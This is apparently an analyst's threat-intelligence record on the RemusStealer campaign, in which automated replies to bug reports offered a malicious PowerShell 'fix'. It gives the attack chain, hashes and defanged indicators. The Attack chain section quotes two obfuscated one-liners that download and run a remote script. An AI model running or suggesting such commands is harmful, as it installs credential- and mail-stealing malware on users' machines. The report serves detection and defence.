---
id: 2026-12-remus-issue-replies
title: Automated replies to bug reports trick developers into installing RemusStealer
source: Palo Alto Networks Unit 42
source_url: https://github.com/PaloAltoNetworks/Unit42-timely-threat-intel/blob/main/2026-12-22-(Tuesday)-Remus-Stealer-Activity.txt
references:
  - https://www.bleepingcomputer.com/news/security/github-fixes-in-openai-codex-claude-code-bug-reports-push-malware/
reliability: B
published: 2026-12-22
observed: 2026-12-19
tlp: CLEAR
attack:
  - {id: T1204.004, name: Malicious Copy and Paste}
  - {id: T1059.001, name: PowerShell}
  - {id: T1027.010, name: Command Obfuscation}
  - {id: T1105, name: Ingress Tool Transfer}
  - {id: T1176.001, name: Browser Extensions}
  - {id: T1071.001, name: Web Protocols}
---

# Summary

Analyst's summary of the Unit 42 post linked above. The facts are theirs, the wording is ours.

From 2026-12-01 to 2026-12-19, in six waves, automated accounts answered bug reports in public
code repositories with a "fix". The fix is a PowerShell command that installs RemusStealer. On
2026-12-19 alone, 85 accounts posted 516 replies across 386 repositories, typically within a
minute of the bug report.

# Attack chain

1. The victim pastes the command into PowerShell. It downloads a script and runs it. The
   domain is assembled from pieces, so that a filter looking for it finds nothing:
   `iex (irm ("s{0}slog.s{1}" -f "y","bs"))`
   A second form was `iex (irm ("syslo{0}.s{1}s" -f "g","b"))`
2. The download server answers browsers with an empty page and only sends the script to
   PowerShell. After a few hours the payload address switches to a harmless program, which
   misleads anyone who checks later.
3. The script saves an archive below %LOCALAPPDATA%\Microsoft\Windows\Caches in a folder with
   a random name, unpacks it, runs the first program in it (runtime.exe in wave 6) and deletes
   the archive.
4. RemusStealer also installs a browser extension that forwards unread webmail every minute.

# Indicators

The post also lists hashes of 15 PowerShell scripts and of one unpacked program. They are left
out here: these exist only in memory, where no file hash rule can see them.

## File hashes (SHA-256)

- 29790535109ccfe6aab8d2cd233ca812b2099dfcfa2be478afebafa5ecc35fd1 - runtime.exe, wave 6
- 50fb79fe196581d095bd5aed6048ada8988207b6c53b9093d282688f57ed1caf - simple.exe, wave 5
- 94719225ff551cf2964985a33cb0e3be50df9f9ba294dcc2ea8573ba8f2490a2 - rxL7XT.exe, wave 5
- 60afe71de858bdfa64f0428e17693610284fdaf90e0aac8e7221e0232fbdfc96 - syscore_assets.exe, wave 4
- 1cfdeb62ed6531a6d2c6804bd34d6586d6b5676b1765aa561f9a987c02d03a8e - another loader, wave 4
- 42f76dcf8f4f257150a939caedd68767327d3b5a6080c10b9e46dee77b66b670 - RemusStealer, wave 3
- ddeed715aa8921c42c4e17b0dd8e3fbfd45f9552b0a503e46e3de5bc241e1a54 - slaifrosix.exe, wave 5

## Malicious domains and URLs

- syslog[.]sbs - script download, wave 6
- syslab[.]sbs - script download, wave 5
- syscore[.]sbs - script download, wave 4
- winsys[.]sbs - script download, wave 3
- wincache[.]sbs - script download, wave 2
- syscache[.]sbs - script download, wave 1
- m1xed[.]onl - C2, receives the stolen mail
- hxxps[:]//m1xed[.]onl/m - receives the stolen mail
- fl4vour[.]onl - C2
- debugfix[.]onl - C2
- lemon8[.]tattoo - C2
- cherry7[.]tattoo - C2
- fruit9[.]wiki - C2
- s0ap[.]wiki - C2
- bew0lkt[.]wiki - C2
- lloomify[.]com - C2
- licrafta[.]com - C2
- hxxp[:]//135.126.63[.]96/storage/id - payload, wave 6
- hxxp[:]//217.60.183[.]125/bin/u - payload, wave 5

## Malicious IP addresses

- 135.126.63[.]96 - payload server, wave 6
- 217.60.183[.]125 - payload server, wave 5
